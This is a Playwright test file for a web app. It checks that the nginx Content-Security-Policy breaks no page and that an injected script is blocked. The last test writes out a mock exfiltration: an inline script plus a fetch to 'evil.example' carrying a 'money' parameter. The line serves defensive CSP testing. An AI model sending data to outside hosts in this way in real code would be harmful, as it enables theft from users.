import { readFileSync } from "node:fs";
import { expect, test } from "@playwright/test";
import { open, pages, useRecording } from "./app";

/** What nginx sends along with the pages. A page that needs more than it allows would only break in Docker. */
const policy = readFileSync("nginx/headers.conf", "utf8").match(/Content-Security-Policy "([^"]+)"/)![1];

test.beforeEach(async ({ page }) => {
  await useRecording(page);
  await page.route(/^http:\/\/localhost:\d+\/(?!api\/|static\/)/, async (route) => {
    const response = await route.fetch();
    await route.fulfill({ response, headers: { ...response.headers(), "content-security-policy": policy } });
  });
  await page.addInitScript(() => {
    const refused: string[] = [];
    Object.assign(window, { refused });
    addEventListener("securitypolicyviolation", (event) => refused.push(`${event.violatedDirective} ${event.blockedURI}`));
  });
});

const refused = (page: import("@playwright/test").Page) => page.evaluate(() => (window as unknown as { refused: string[] }).refused);

for (const path of pages) {
  test(`${path || "the dashboard"} needs nothing that is refused`, async ({ page }) => {
    await open(page, path);
    expect(await refused(page)).toEqual([]);
  });
}

test("a script that gets into a page does not run", async ({ page }) => {
  await open(page, "");
  const ran = await page.evaluate(async () => {
    const script = document.createElement("script");
    script.textContent = "window.stolen = true";
    document.body.append(script);
    await fetch("https://evil.example/?money=1").catch(() => undefined);
    return "stolen" in window;
  });
  expect(ran).toBe(false);
  expect((await refused(page)).join()).toContain("evil.example");
});
